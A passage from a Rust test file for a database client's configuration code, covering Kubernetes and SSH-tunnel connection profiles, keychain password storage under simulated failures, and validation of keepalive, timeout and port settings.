            resource: resource.into(),
            kubeconfig: String::new(),
            kubectl: String::new(),
        }),
        read_only: false,
        keepalive: None,
        connect_timeout: None,
        statement_timeout: None,
        mcp_exposed: false,
        mcp_writes: WritePolicy::Deny,
        mcp_functions: Vec::new(),
        session: Default::default(),
        masking: Default::default(),
    }
}

#[test]
fn kubernetes_connections_are_written_resolved_and_validated() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("conn-k8s");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    let id = add_connection(
        &config,
        &kubernetes_connection("svc/orders-db"),
        None,
        &backend,
    )
    .unwrap();
    let path = fx
        .repo()
        .join(format!(".spelaion/connections/{}.toml", id.path));
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(
        content.contains("[kubernetes]") && content.contains("resource = \"svc/orders-db\""),
        "{content}"
    );
    assert!(!content.contains("host"), "no host needed: {content}");
    assert!(
        !content.contains("port"),
        "the default port is implied: {content}"
    );

    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve(&id)
        .unwrap();
    assert!(resolved.tunnel.is_none());
    let k = resolved.kubernetes.unwrap();
    assert_eq!(
        (k.context.as_deref(), k.namespace.as_deref()),
        (Some("kind-orders"), Some("shop"))
    );
    assert_eq!(
        (k.resource.as_str(), k.kubectl.as_str()),
        ("svc/orders-db", "kubectl")
    );
    assert_eq!(
        (resolved.params.host.as_str(), resolved.params.port),
        ("localhost", 5432)
    );

    // Editing: another resource and port, then back to a plain connection.
    let entry = config.connection(&id).unwrap();
    let mut draft = ConnectionDraft::from_entry(entry);
    assert_eq!(draft.kubernetes.as_ref().unwrap().resource, "svc/orders-db");
    draft.kubernetes.as_mut().unwrap().resource = "deployment/orders".into();
    draft.port = Some(6432);
    spelaion_config::update_connection(&config, &id, &draft, None, &backend).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(
        content.contains("deployment/orders") && content.contains("port = 6432"),
        "{content}"
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let mut plain = ConnectionDraft::from_entry(config.connection(&id).unwrap());
    plain.kubernetes = None;
    plain.host = "db.internal".into();
    spelaion_config::update_connection(&config, &id, &plain, None, &backend).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(
        !content.contains("kubernetes") && content.contains("db.internal"),
        "{content}"
    );

    for bad in ["orders-db", "secret/orders", "svc/", "svc/Orders_DB"] {
        let mut draft = kubernetes_connection(bad);
        draft.name = format!("bad {bad}");
        assert!(
            add_connection(&config, &draft, None, &backend).is_err(),
            "{bad}"
        );
    }
}

#[test]
fn kubernetes_and_an_ssh_tunnel_do_not_mix() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("conn-k8s-both");
    std::fs::create_dir_all(fx.repo().join(".spelaion/connections")).unwrap();
    std::fs::write(
        fx.repo().join(".spelaion/connections/mixed.toml"),
        "schema_version = 1\nengine = \"postgres\"\ndatabase = \"d\"\nuser = \"u\"\ntunnel = \"jump\"\n[kubernetes]\nresource = \"svc/db\"\n",
    )
    .unwrap();
    std::fs::write(
        fx.repo().join(".spelaion/connections/local.toml"),
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"x.db\"\n[kubernetes]\nresource = \"svc/db\"\n",
    )
    .unwrap();
    std::fs::create_dir_all(fx.repo().join(".spelaion/tunnels")).unwrap();
    std::fs::write(
        fx.repo().join(".spelaion/tunnels/jump.toml"),
        "schema_version = 1
[[hops]]
host = \"bastion\"
user = \"ops\"
",
    )
    .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let problems = format!("{:?}", config.problems);
    assert!(problems.contains("SQLite is a local file"), "{problems}");
    // The profile could be a Kubernetes one (ADR-050): only resolving knows it is not.
    let mut trust = TrustStore::load(&fx.user()).unwrap();
    trust.trust(&config).unwrap();
    let id = ConnectionId {
        source: Source::Workspace,
        path: "mixed".into(),
    };
    let error = Resolver::new(&config, &trust, &FakeBackend::default())
        .resolve(&id)
        .unwrap_err()
        .to_string();
    assert!(error.contains("not both"), "{error}");
}

#[test]
fn new_tunnels_are_written_without_secrets_and_load_back() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-add");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    let mut draft = two_hop_tunnel();
    draft.hops[0].port = Some(22);
    draft.hops[1].port = Some(2222);
    let name = add_tunnel(
        &config,
        &draft,
        &vec![None, Some(Secret::new("hop-secret"))].into(),
        &backend,
    )
    .unwrap();
    assert_eq!(name, "bastion-eu");
    let path = fx.repo().join(".spelaion/tunnels/bastion-eu.toml");
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(content.starts_with("#:schema "), "{content}");
    assert!(!content.contains("hop-secret"), "{content}");
    assert_eq!(
        content.matches("port").count(),
        1,
        "the default SSH port is implied: {content}"
    );
    assert_eq!(
        backend
            .keychain
            .lock()
            .unwrap()
            .get(&repo_hop(&fx, "bastion-eu", 1))
            .map(String::as_str),
        Some("hop-secret")
    );

    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let entry = config.tunnel_for(Source::Workspace, "bastion-eu").unwrap();
    assert_eq!(TunnelDraft::from_entry(entry).hops.len(), 2);
    // Resolving finds the stored password for hop 2 and nothing for the agent hop.
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve_tunnel_draft(&TunnelDraft::from_entry(entry))
        .unwrap();
    assert_eq!(resolved.hops[0].password, Password::None);
    assert_eq!(
        resolved.hops[1].password,
        Password::Value(Secret::new("hop-secret"))
    );
    assert_eq!(resolved.hops[1].port, 2222);

    assert!(
        add_tunnel(&config, &draft, &TunnelPasswords::default(), &backend).is_err(),
        "never overwrites"
    );
}

#[test]
fn a_network_profile_only_has_the_passwords_typed_for_it() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("leftover-tunnel");
    let hop_of = |i| repo_hop(&fx, "bastion-eu", i);
    let config = load(Some(&fx.repo()), &fx.user());
    let proxy = proxy_account(&config, Source::Workspace, "bastion-eu");
    let path = fx.repo().join(".spelaion/tunnels/bastion-eu.toml");
    let backend = FakeBackend::default();
    let leave = || {
        for account in [hop_of(0), hop_of(1), proxy.clone()] {
            backend.keychain_set(&account, "another's").unwrap();
        }
    };
    let saves_password = |draft: &mut TunnelDraft, i: usize| {
        draft.hops[i].auth = vec![SshAuth::Password];
        draft.hops[i].password = PasswordChoice::Keychain;
    };
    let mut draft = two_hop_tunnel();
    saves_password(&mut draft, 0);
    draft.proxy = Some(proxy_draft("proxy.example.com"));

    leave();
    let typed = vec![None, Some(Secret::new("typed"))].into();
    add_tunnel(&config, &draft, &typed, &backend).unwrap();
    assert_eq!(held(&backend, &hop_of(0)), None);
    assert_eq!(held(&backend, &hop_of(1)).as_deref(), Some("typed"));
    assert_eq!(held(&backend, &proxy), None);
    std::fs::remove_file(&path).unwrap();

    // What cannot be forgotten is said, and no profile is left that would use it.
    let locked = FakeBackend {
        fail_keychain: true,
        ..FakeBackend::default()
    };
    let none = TunnelPasswords::default();
    let error = add_tunnel(&config, &draft, &none, &locked).unwrap_err();
    assert!(matches!(error, ResolveError::Secret { .. }), "{error}");
    assert!(!path.exists());

    // An edit that starts saving one, in a hop it had, a new one or the proxy.
    let mut before = two_hop_tunnel();
    before.hops.truncate(1);
    add_tunnel(&config, &before, &none, &backend).unwrap();
    leave();
    let config = load(Some(&fx.repo()), &fx.user());
    update_tunnel(
        &config,
        Source::Workspace,
        "bastion-eu",
        &draft,
        &typed,
        &backend,
    )
    .unwrap();
    assert_eq!(held(&backend, &hop_of(0)), None);
    assert_eq!(held(&backend, &hop_of(1)).as_deref(), Some("typed"));
    assert_eq!(held(&backend, &proxy), None);
}

/// A keychain that fails from one of its uses on, or only at that one.
struct FailsAt {
    inner: FakeBackend,
    left: Mutex<usize>,
    and_after: bool,
}

impl FailsAt {
    fn used(&self) -> Result<(), String> {
        let mut left = self.left.lock().unwrap();
        match *left {
            0 => return Err("keychain gone".into()),
            1 if self.and_after => *left = 0,
            1 => *left = usize::MAX,
            usize::MAX => return Ok(()),
            _ => {
                *left -= 1;
                return Ok(());
            }
        }
        Err("keychain gone".into())
    }

    fn failed(&self) -> bool {
        matches!(*self.left.lock().unwrap(), 0 | usize::MAX)
    }
}

impl SecretBackend for FailsAt {
    fn keychain_get(&self, account: &str) -> Result<Option<String>, String> {
        self.used()?;
        self.inner.keychain_get(account)
    }

    fn keychain_set(&self, account: &str, secret: &str) -> Result<(), String> {
        self.used()?;
        self.inner.keychain_set(account, secret)
    }

    fn keychain_delete(&self, account: &str) -> Result<(), String> {
        self.used()?;
        self.inner.keychain_delete(account)
    }

    fn env(&self, name: &str) -> Option<String> {
        self.inner.env(name)
    }

    fn run(&self, program: &str, args: &[&str]) -> Result<String, spelaion_config::CommandError> {
        self.inner.run(program, args)
    }

    fn run_shell(&self, command: &str) -> Result<String, spelaion_config::CommandError> {
        self.inner.run_shell(command)
    }
}

/// A profile of these servers, in order, each with its password in the keychain; one written
/// `agent:…` saves none. The proxy too, when there is one.
fn servers_tunnel(hosts: &[&str], proxy: Option<&str>) -> TunnelDraft {
    let mut draft = two_hop_tunnel();
    draft.hops = hosts
        .iter()
        .map(|host| match host.strip_prefix("agent:") {
            Some(host) => hop(host, "ana", vec![SshAuth::Agent], PasswordChoice::None),
            None => hop(
                host,
                "ana",
                vec![SshAuth::Password],
                PasswordChoice::Keychain,
            ),
        })
        .collect();
    draft.proxy = proxy.map(proxy_draft);
    draft
}

/// Wherever the keychain fails while a profile is saved, no server is left with the password of
/// another (SDB-858). Each password here is the name of its server.
#[test]
fn a_keychain_that_fails_halfway_never_leaves_a_password_for_another_server() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("halfway");
    let path = fx.repo().join(".spelaion/tunnels/bastion-eu.toml");
    let proxy_name = {
        let config = load(Some(&fx.repo()), &fx.user());
        proxy_account(&config, Source::Workspace, "bastion-eu")
    };
    // Every password the saved file would use: the name it has in the keychain and its server.
    let uses = |config: &spelaion_config::Config| {
        let entry = config.tunnel_for(Source::Workspace, "bastion-eu").unwrap();
        let mut uses = Vec::new();
        for (i, hop) in entry.file.hops.iter().enumerate() {
            if hop.password.is_some() {
                uses.push((repo_hop(&fx, "bastion-eu", i), hop.host.clone()));
            }
        }
        if let Some(proxy) = &entry.file.proxy {
            uses.push((proxy_name.clone(), proxy.host.clone()));
        }
        uses
    };
    type Servers = (&'static [&'static str], Option<&'static str>);
    let edits: [(Servers, Servers); 9] = [
        ((&["a"], None), (&["b"], None)),
        // One is replaced and another added.
        ((&["a"], None), (&["b", "c"], None)),
        ((&["a", "b"], None), (&["c", "d", "e"], None)),
        // One is taken out, and the next ones take its place.
        ((&["a", "b"], None), (&["b"], None)),
        ((&["a", "b", "c"], None), (&["b", "c"], None)),
        ((&["a", "b"], None), (&["b", "a"], None)),
        // One starts saving its password, and one stops.
        ((&["a", "agent:b"], None), (&["agent:a", "b"], None)),
        // The proxy.
        ((&["a"], Some("p")), (&["b"], Some("q"))),
        ((&["a", "b"], Some("p")), (&["b"], None)),
    ];
    let (mut failures, mut kept) = (0, 0);
    for (before, after) in edits {
        let _ = std::fs::remove_file(&path);
        let config = load(Some(&fx.repo()), &fx.user());
        let none = TunnelPasswords::default();
        let old = servers_tunnel(before.0, before.1);
        add_tunnel(&config, &old, &none, &FakeBackend::default()).unwrap();
        let original = std::fs::read(&path).unwrap();
        let new = servers_tunnel(after.0, after.1);
        // Each one typed, or only those of the servers whose place changes.
        for all_typed in [true, false] {
            for and_after in [true, false] {
                for at in 1.. {
                    std::fs::write(&path, &original).unwrap();
                    let config = load(Some(&fx.repo()), &fx.user());
                    let backend = FailsAt {
                        inner: FakeBackend::default(),
                        left: Mutex::new(at),
                        and_after,
                    };
                    let had = uses(&config);
                    for i in 0..3 {
                        let left_there = repo_hop(&fx, "bastion-eu", i);
                        backend
                            .inner
                            .keychain_set(&left_there, "another's")
                            .unwrap();
                    }
                    for (account, server) in &had {
                        backend.inner.keychain_set(account, server).unwrap();
                    }
                    let typed = |server: &str, was: Option<&&str>| {
                        (all_typed || was != Some(&server)).then(|| Secret::new(server))
                    };
                    let passwords = TunnelPasswords {
                        hops: (after.0.iter().enumerate())
                            .map(|(i, server)| typed(server, before.0.get(i)))
                            .collect(),
                        proxy: after.1.and_then(|server| typed(server, before.1.as_ref())),
                    };
                    let saved = update_tunnel(
                        &config,
                        Source::Workspace,
                        "bastion-eu",
                        &new,
                        &passwords,
                        &backend,
                    );
                    let case = format!(
                        "{before:?} to {after:?}, all typed {all_typed}, fails at {at}, and after {and_after}: {saved:?}"
                    );
                    let now = uses(&load(Some(&fx.repo()), &fx.user()));
                    let went_back = std::fs::read(&path).unwrap() == original;
                    for (account, server) in &now {
                        let held = held(&backend.inner, account);
                        let its_own = held.as_ref() == Some(server);
                        assert!(its_own || held.is_none(), "{case}: {server} has {held:?}");
                        // One that did not change is never lost, and a save that ends has all.
                        let same = had.contains(&(account.clone(), server.clone()))
                            && after.0.iter().chain(&after.1).any(|s| s == server)
                            && uses_same(&before, &after, server);
                        assert!(its_own || (saved.is_err() && !same), "{case}: {server}");
                    }
                    assert_eq!(saved.is_err(), backend.failed(), "{case}");
                    let Err(error) = saved else {
                        assert!(!went_back, "{case}");
                        break;
                    };
                    failures += 1;
                    kept += usize::from(!went_back);
                    // A profile that does not go back is said.
                    let said = error.to_string().contains("was saved with its new servers");
                    assert_eq!(said, !went_back, "{case}");
                }
            }
        }
    }
    // Both ends were seen, and going back is the usual one.
    assert!(kept > 0 && failures > kept * 2, "{kept} of {failures}");
}

/// The same for a connection (SDB-885): wherever the keychain fails while it is saved, the server
/// its file ends with never has the password of another. Each password is the name of its server.
#[test]
fn a_keychain_that_fails_halfway_never_leaves_a_connection_with_anothers_password() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("halfway-connection");
    let id = ws("prod/eu/orders-prod");
    let account = repo_account(&fx, "prod/eu/orders-prod");
    let path = fx
        .repo()
        .join(".spelaion/connections/prod/eu/orders-prod.toml");
    let base = ConnectionDraft {
        password: PasswordChoice::Keychain,
        ..postgres_draft()
    };
    let asks = ConnectionDraft {
        password: PasswordChoice::Prompt,
        ..base.clone()
    };
    let host = ConnectionDraft {
        host: "elsewhere.example".into(),
        ..base.clone()
    };
    let port = ConnectionDraft {
        port: Some(6543),
        ..base.clone()
    };
    let user = ConnectionDraft {
        user: "other".into(),
        ..base.clone()
    };
    let described = ConnectionDraft {
        description: "Edited".into(),
        ..base.clone()
    };
    // What it was and will be, and whether it is the same server.
    let edits = [
        ("host", &base, &host, false),
        ("port", &base, &port, false),
        ("user", &base, &user, false),
        ("starts saving it", &asks, &host, false),
        ("stops saving it", &base, &asks, false),
        ("same server", &base, &described, true),
    ];
    let (mut failures, mut kept) = (0, 0);
    for (what, before, after, same) in edits {
        let _ = std::fs::remove_file(&path);
        let config = load(Some(&fx.repo()), &fx.user());
        add_connection(&config, before, None, &FakeBackend::default()).unwrap();
        let original = std::fs::read(&path).unwrap();
        for and_after in [true, false] {
            for at in 1.. {
                std::fs::write(&path, &original).unwrap();
                let config = load(Some(&fx.repo()), &fx.user());
                let backend = FailsAt {
                    inner: FakeBackend::default(),
                    left: Mutex::new(at),
                    and_after,
                };
                backend.inner.keychain_set(&account, "old").unwrap();
                let typed = Secret::new("new");
                let saved =
                    spelaion_config::update_connection(&config, &id, after, Some(&typed), &backend);
                let case = format!("{what}, fails at {at}, and after {and_after}: {saved:?}");
                let went_back = std::fs::read(&path).unwrap() == original;
                let has = held(&backend.inner, &account);
                let uses = if went_back { before } else { after };
                if uses.password == PasswordChoice::Keychain && !same {
                    let its_own = if went_back { "old" } else { "new" };
                    assert!(
                        has.is_none() || has.as_deref() == Some(its_own),
                        "{case}: {has:?}"
                    );
                }
                assert_eq!(saved.is_err(), backend.failed(), "{case}");
                let Err(error) = saved else {
                    assert!(!went_back, "{case}");
                    let saves = after.password == PasswordChoice::Keychain;
                    assert_eq!(has.as_deref(), saves.then_some("new"), "{case}");
                    break;
                };
                failures += 1;
                kept += usize::from(!went_back);
                let said = error.to_string().contains("was saved with its new server");
                assert_eq!(said, !went_back, "{case}");
                // The same server's is never lost.
                assert!(!same || has.is_some(), "{case}");
            }
        }
    }
    assert!(kept > 0 && failures > kept, "{kept} of {failures}");

    // With none typed, the saved one stays with the new server, as the form says.
    std::fs::remove_file(&path).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    add_connection(&config, &base, Some(&Secret::new("old")), &backend).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    spelaion_config::update_connection(&config, &id, &host, None, &backend).unwrap();
    assert_eq!(held(&backend, &account).as_deref(), Some("old"));
}

/// A new connection that is not kept leaves no password either.
#[test]
fn a_new_connection_whose_password_is_not_read_back_leaves_none() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("new-halfway");
    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft {
        password: PasswordChoice::Keychain,
        ..postgres_draft()
    };
    // Saved at its first use, and not read at the second.
    let backend = FailsAt {
        inner: FakeBackend::default(),
        left: Mutex::new(2),
        and_after: false,
    };
    add_connection(&config, &draft, Some(&Secret::new("typed")), &backend).unwrap_err();
    let account = repo_account(&fx, "prod/eu/orders-prod");
    assert_eq!(held(&backend.inner, &account), None);
}

/// Whether a server keeps its place in a profile of [`servers_tunnel`].
fn uses_same(
    before: &(&[&str], Option<&str>),
    after: &(&[&str], Option<&str>),
    server: &str,
) -> bool {
    let place = |servers: &(&[&str], Option<&str>)| {
        let hop = servers.0.iter().position(|s| *s == server);
        (hop, servers.1 == Some(server))
    };
    place(before) == place(after)
}

/// A new connection that asks for its password has nothing to do with the keychain.
#[test]
fn a_new_connection_that_asks_does_not_need_the_keychain() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("asks");
    let config = load(Some(&fx.repo()), &fx.user());
    let locked = FakeBackend {
        fail_keychain: true,
        ..FakeBackend::default()
    };
    let mut draft = postgres_draft();
    draft.password = PasswordChoice::Prompt;
    add_connection(&config, &draft, None, &locked).unwrap();
}

/// A hop that starts saving its password had none, whatever the others of its profile had.
#[test]
fn a_hop_that_starts_saving_its_password_does_not_take_the_one_left_there() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("leftover-hop");
    let backend = FakeBackend::default();
    let none = TunnelPasswords::default();
    let config = load(Some(&fx.repo()), &fx.user());
    let before = servers_tunnel(&["a", "agent:b"], None);
    add_tunnel(&config, &before, &none, &backend).unwrap();
    let hop_of = |i| repo_hop(&fx, "bastion-eu", i);
    backend.keychain_set(&hop_of(0), "a").unwrap();
    backend.keychain_set(&hop_of(1), "another's").unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let after = servers_tunnel(&["a", "b"], None);
    let (source, name) = (Source::Workspace, "bastion-eu");
    update_tunnel(&config, source, name, &after, &none, &backend).unwrap();
    assert_eq!(held(&backend, &hop_of(0)).as_deref(), Some("a"));
    assert_eq!(held(&backend, &hop_of(1)), None);
}

#[test]
fn invalid_tunnels_explain_what_is_wrong() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-invalid");
    let config = load(Some(&fx.repo()), &fx.user());
    let error = |draft: TunnelDraft| draft.to_file(&config).unwrap_err().message;
    assert!(
        error(TunnelDraft {
            name: "??".into(),
            ..two_hop_tunnel()
        })
        .contains("name")
    );
    assert!(
        error(TunnelDraft {
            hops: vec![],
            ..two_hop_tunnel()
        })
        .contains("hop")
    );
    let mut no_host = two_hop_tunnel();
    no_host.hops[1].host = " ".into();
    assert!(error(no_host).contains("hop 2: the host"));
    let mut no_auth = two_hop_tunnel();
    no_auth.hops[0].auth.clear();
    assert!(error(no_auth).contains("hop 1"));
    // A password is only kept for methods that use it.
    let mut agent = two_hop_tunnel();
    agent.hops[0].password = PasswordChoice::Prompt;
    assert_eq!(agent.to_file(&config).unwrap().hops[0].password, None);
    // Untrusted repository: testing is refused, like for connections.
    let untrusted = TrustStore::load(&fx.user()).unwrap();
    assert!(matches!(
        Resolver::new(&config, &untrusted, &FakeBackend::default())
            .resolve_tunnel_draft(&two_hop_tunnel()),
        Err(ResolveError::Untrusted { .. })
    ));
}

const HAND_WRITTEN_TUNNEL: &str = "# Production bastions: ask the infra team before changing\nschema_version = 1\n\n[[hops]]\nhost = \"jump.example.com\" # public\nuser = \"ana\"\nauth = [\"agent\"]\ncommand = \"ssh -W %h:%p corp-gateway\"\n\n[[hops]]\nhost = \"10.0.0.5\"\nuser = \"deploy\"\nauth = [\"password\"]\npassword = { secret = \"keychain\" }\n";

#[test]
fn editing_tunnels_keeps_comments_and_commands_and_never_reuses_a_password_elsewhere() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-edit");
    let path = fx.write("repo/.spelaion/tunnels/prod.toml", HAND_WRITTEN_TUNNEL);
    let backend = FakeBackend::default();
    backend
        .keychain_set(&repo_hop(&fx, "prod", 1), "old")
        .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();

    // Same servers, new port on hop 1: comments, `command` and the stored password stay.
    let mut draft = TunnelDraft::from_entry(entry);
    draft.hops[0].port = Some(2200);
    update_tunnel(
        &config,
        Source::Workspace,
        "prod",
        &draft,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(content.starts_with("# Production bastions"), "{content}");
    assert!(
        content.contains("host = \"jump.example.com\" # public"),
        "{content}"
    );
    assert!(
        content.contains("command = \"ssh -W %h:%p corp-gateway\""),
        "{content}"
    );
    assert!(content.contains("port = 2200"), "{content}");
    assert!(
        backend
            .keychain
            .lock()
            .unwrap()
            .contains_key(&repo_hop(&fx, "prod", 1))
    );

    // Hop 2 now points to another server without a new password: the old one is forgotten,
    // so it is never sent to a host it was not meant for.
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();
    let mut moved = TunnelDraft::from_entry(entry);
    moved.hops[1].host = "10.0.0.9".into();
    update_tunnel(
        &config,
        Source::Workspace,
        "prod",
        &moved,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    assert!(
        !backend
            .keychain
            .lock()
            .unwrap()
            .contains_key(&repo_hop(&fx, "prod", 1))
    );

    // A third hop is appended; removing it again leaves two.
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();
    let mut longer = TunnelDraft::from_entry(entry);
    longer.hops.push(hop(
        "db-gw",
        "ana",
        vec![SshAuth::Key],
        PasswordChoice::None,
    ));
    update_tunnel(
        &config,
        Source::Workspace,
        "prod",
        &longer,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();
    assert_eq!(entry.file.hops.len(), 3);
    let mut shorter = TunnelDraft::from_entry(entry);
    shorter.hops.truncate(2);
    update_tunnel(
        &config,
        Source::Workspace,
        "prod",
        &shorter,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    assert_eq!(
        config
            .tunnel_for(Source::Workspace, "prod")
            .unwrap()
            .file
            .hops
            .len(),
        2
    );

    // Invalid edits leave the file as it was.
    let before = std::fs::read_to_string(&path).unwrap();
    let mut broken = shorter.clone();
    broken.hops[0].user = String::new();
    assert!(
        update_tunnel(
            &config,
            Source::Workspace,
            "prod",
            &broken,
            &TunnelPasswords::default(),
            &backend
        )
        .is_err()
    );
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
}

#[test]
fn tunnel_keepalives_are_edited_validated_and_resolved() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-keepalive");
    let path = fx.write("repo/.spelaion/tunnels/prod.toml", HAND_WRITTEN_TUNNEL);
    let backend = FakeBackend::default();
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();
    assert_eq!(
        TunnelDraft::from_entry(entry).options,
        TunnelDraftOptions::default()
    );

    let mut draft = TunnelDraft::from_entry(entry);
    draft.options.keepalive_interval = Some(30);
    draft.options.keepalive_count = Some(0);
    update_tunnel(
        &config,
        Source::Workspace,
        "prod",
        &draft,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(content.starts_with("# Production bastions"), "{content}");
    assert!(content.contains("keepalive_interval = 30"), "{content}");
    assert!(content.contains("keepalive_count = 0"), "{content}");
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();
    assert_eq!(TunnelDraft::from_entry(entry).options, draft.options);
    let settings = TunnelSettings::of(&entry.file);
    assert_eq!(
        settings.keepalive_interval,
        Some(std::time::Duration::from_secs(30))
    );
    assert_eq!(settings.keepalive_count, 0);

    // Back to the defaults: the keys leave the file.
    let mut defaults = TunnelDraft::from_entry(entry);
    defaults.options.keepalive_interval = Some(TunnelFile::DEFAULT_KEEPALIVE_INTERVAL);
    defaults.options.keepalive_count = None;
    update_tunnel(
        &config,
        Source::Workspace,
        "prod",
        &defaults,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(!content.contains("keepalive"), "{content}");
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();
    let settings = TunnelSettings::of(&entry.file);
    assert_eq!(
        settings.keepalive_interval,
        Some(std::time::Duration::from_secs(15))
    );
    assert_eq!(settings.keepalive_count, 3);

    // 0 turns them off.
    let mut off = TunnelDraft::from_entry(entry);
    off.options.keepalive_interval = Some(0);
    update_tunnel(
        &config,
        Source::Workspace,
        "prod",
        &off,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();
    assert_eq!(TunnelSettings::of(&entry.file).keepalive_interval, None);

    // The connect timeout is written and resolved the same way.
    let mut timeout = TunnelDraft::from_entry(entry);
    timeout.options.connect_timeout = Some(40);
    update_tunnel(
        &config,
        Source::Workspace,
        "prod",
        &timeout,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    assert!(
        std::fs::read_to_string(&path)
            .unwrap()
            .contains("connect_timeout = 40")
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::Workspace, "prod").unwrap();
    assert_eq!(
        TunnelSettings::of(&entry.file).connect_timeout,
        std::time::Duration::from_secs(40)
    );
    for bad in [0, 601] {
        let mut wrong = TunnelDraft::from_entry(entry);
        wrong.options.connect_timeout = Some(bad);
        let error = wrong.to_file(&config).unwrap_err().message;
        assert!(error.contains("connect_timeout"), "{error}");
    }

    // Out of range: refused, in the form and in a hand-written file.
    let mut huge = TunnelDraft::from_entry(entry);
    huge.options.keepalive_interval = Some(100_000);
    let error = huge.to_file(&config).unwrap_err().message;
    assert!(error.contains("keepalive_interval"), "{error}");
    let mut many = TunnelDraft::from_entry(entry);
    many.options.keepalive_count = Some(5_000);
    let error = many.to_file(&config).unwrap_err().message;
    assert!(error.contains("keepalive_count"), "{error}");
    fx.write(
        "repo/.spelaion/tunnels/broken.toml",
        "schema_version = 1\nkeepalive_interval = -1\n\n[[hops]]\nhost = \"h\"\nuser = \"u\"\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(
        config
            .problems
            .iter()
            .any(|p| p.file.ends_with("broken.toml")),
        "{:?}",
        config.problems
    );
}

#[test]
fn local_ports_come_from_the_connection_or_the_personal_range() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("local-ports");
    let path = fx.write(
        "repo/.spelaion/connections/prod/orders.toml",
        &format!("# Pinned for the reporting tool\n{ORDERS}"),
    );
    fx.write("repo/.spelaion/tunnels/bastion.toml", BASTION);
    fx.write("user/user.toml", "[vars]\ndb_user = \"ana\"\n");
    let backend = FakeBackend {
        env: BTreeMap::from([("REGION".into(), "eu".into())]),
        ..Default::default()
    };
    let resolve = |fx: &Fixture| {
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(config.problems.is_empty(), "{:?}", config.problems);
        Resolver::new(&config, &fx.trusted(), &backend)
            .resolve(&ws("prod/orders"))
            .unwrap()
            .local_port
    };
    assert_eq!(resolve(&fx), LocalPort::Any);

    // The personal range applies to connections without a port of their own.
    fx.write(
        "user/user.toml",
        "[vars]\ndb_user = \"ana\"\n\n[tunnels]\nport_min = 20000\nport_max = 20010\n",
    );
    assert_eq!(
        resolve(&fx),
        LocalPort::Range {
            min: 20000,
            max: 20010
        }
    );

    // The form writes local_port (keeping comments), and the connection's port wins.
    let config = load(Some(&fx.repo()), &fx.user());
    let id = ws("prod/orders");
    let draft = ConnectionDraft {
        local_port: Some(15432),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &draft, None, &backend).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(
        content.starts_with("# Pinned for the reporting tool"),
        "{content}"
    );
    assert!(content.contains("local_port = 15432"), "{content}");
